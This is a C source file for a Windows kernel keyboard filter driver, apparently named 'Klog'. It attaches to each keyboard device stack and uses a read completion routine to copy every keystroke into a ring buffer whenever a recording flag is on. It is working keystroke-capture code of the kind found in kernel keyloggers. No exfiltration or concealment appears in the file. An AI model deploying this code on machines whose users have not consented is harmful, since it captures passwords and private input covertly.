// filter.c — Per-keyboard filter device: AddDevice, IRP forwarding,
// IRP_MJ_READ interception with completion routine.

#include "common.h"

// Forward decl.
static IO_COMPLETION_ROUTINE KlogReadCompletion;

// --- AddDevice — called by PnP for each keyboard arrival --------------------
NTSTATUS
KlogAddDevice(
    _In_ PDRIVER_OBJECT DriverObject,
    _In_ PDEVICE_OBJECT PhysicalDeviceObject
)
{
    NTSTATUS status;
    PDEVICE_OBJECT filterDevice = NULL;

    status = IoCreateDevice(
        DriverObject,
        sizeof(KLOG_FILTER_EXTENSION),
        NULL,                           // unnamed
        FILE_DEVICE_KEYBOARD,
        FILE_DEVICE_SECURE_OPEN,
        FALSE,
        &filterDevice
    );
    if (!NT_SUCCESS(status)) {
        return status;
    }

    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)filterDevice->DeviceExtension;
    RtlZeroMemory(ext, sizeof(*ext));
    IoInitializeRemoveLock(&ext->RemoveLock, KLOG_POOL_TAG, 0, 0);

    // Attach above the existing keyboard stack (terminates at kbdclass).
    ext->LowerDevice = IoAttachDeviceToDeviceStack(filterDevice, PhysicalDeviceObject);
    if (ext->LowerDevice == NULL) {
        IoDeleteDevice(filterDevice);
        return STATUS_DEVICE_NOT_CONNECTED;
    }

    // Inherit characteristics so PnP/I/O behavior is consistent.
    filterDevice->Flags |= ext->LowerDevice->Flags
                         & (DO_BUFFERED_IO | DO_DIRECT_IO | DO_POWER_PAGABLE);
    filterDevice->DeviceType      = ext->LowerDevice->DeviceType;
    filterDevice->Characteristics = ext->LowerDevice->Characteristics;
    filterDevice->Flags &= ~DO_DEVICE_INITIALIZING;

    return STATUS_SUCCESS;
}

// --- Pass-through dispatch (default for IRPs we don't care about) -----------
NTSTATUS
KlogDispatchPassThrough(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)DeviceObject->DeviceExtension;
    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

// --- Power IRP forwarding (must use PoCallDriver) ---------------------------
NTSTATUS
KlogDispatchPower(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)DeviceObject->DeviceExtension;
    PoStartNextPowerIrp(Irp);
    IoSkipCurrentIrpStackLocation(Irp);
    return PoCallDriver(ext->LowerDevice, Irp);
}

// --- PnP dispatch — must observe IRP_MN_REMOVE_DEVICE -----------------------
NTSTATUS
KlogDispatchPnp(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)DeviceObject->DeviceExtension;
    PIO_STACK_LOCATION    stack = IoGetCurrentIrpStackLocation(Irp);

    if (stack->MinorFunction == IRP_MN_REMOVE_DEVICE) {
        // Wait for in-flight IRPs to drain via the remove lock, then forward,
        // detach, and delete.
        IoReleaseRemoveLockAndWait(&ext->RemoveLock, Irp);

        IoSkipCurrentIrpStackLocation(Irp);
        NTSTATUS status = IoCallDriver(ext->LowerDevice, Irp);

        IoDetachDevice(ext->LowerDevice);
        IoDeleteDevice(DeviceObject);
        return status;
    }

    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

// --- IRP_MJ_READ — forward with completion routine to snoop the buffer ------
NTSTATUS
KlogDispatchRead(
    _In_ PDEVICE_OBJECT DeviceObject,
    _Inout_ PIRP        Irp
)
{
    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)DeviceObject->DeviceExtension;

    // Acquire remove lock to keep the device alive across the async read.
    NTSTATUS status = IoAcquireRemoveLock(&ext->RemoveLock, Irp);
    if (!NT_SUCCESS(status)) {
        Irp->IoStatus.Status = status;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return status;
    }

    // Copy our stack slot to the next layer's so we can install a completion.
    IoCopyCurrentIrpStackLocationToNext(Irp);
    IoSetCompletionRoutine(
        Irp,
        KlogReadCompletion,
        ext,                           // pass extension as context (need lock)
        TRUE, TRUE, TRUE               // invoke on success / error / cancel
    );

    return IoCallDriver(ext->LowerDevice, Irp);
}

// --- Read completion routine ------------------------------------------------
//
// Runs at IRQL <= DISPATCH_LEVEL, so:
//   * Only NonPagedPool memory may be touched.
//   * No file I/O, no blocking primitives. Push to ring buffer + signal worker.
//   * Must propagate the IRP — never return STATUS_MORE_PROCESSING_REQUIRED.
//   * Must IoMarkIrpPending if PendingReturned was set on the way in.
static NTSTATUS
KlogReadCompletion(
    _In_     PDEVICE_OBJECT DeviceObject,
    _In_     PIRP           Irp,
    _In_opt_ PVOID          Context
)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    PKLOG_FILTER_EXTENSION ext = (PKLOG_FILTER_EXTENSION)Context;

    if (NT_SUCCESS(Irp->IoStatus.Status)
        && Irp->IoStatus.Information >= sizeof(KEYBOARD_INPUT_DATA)
        && InterlockedCompareExchange(&g_Recording, 1, 1) == 1
        && g_Ring != NULL)
    {
        PCKEYBOARD_INPUT_DATA buf =
            (PCKEYBOARD_INPUT_DATA)Irp->AssociatedIrp.SystemBuffer;
        ULONG count = (ULONG)(Irp->IoStatus.Information / sizeof(KEYBOARD_INPUT_DATA));
        BOOLEAN any = FALSE;

        for (ULONG i = 0; i < count; i++) {
            if (KlogRingPush(g_Ring, &buf[i])) {
                any = TRUE;
            }
        }
        if (any) {
            // KeSetEvent at DISPATCH_LEVEL is safe.
            KeSetEvent(&g_WorkerEvent, IO_NO_INCREMENT, FALSE);
        }
    }

    if (Irp->PendingReturned) {
        IoMarkIrpPending(Irp);
    }

    // Release the remove lock so REMOVE_DEVICE can proceed if it's waiting.
    if (ext) {
        IoReleaseRemoveLock(&ext->RemoveLock, Irp);
    }

    // STATUS_SUCCESS lets the IRP continue up to Win32k. STATUS_MORE_PROCESSING_REQUIRED
    // would lock the keyboard.
    return STATUS_SUCCESS;
}
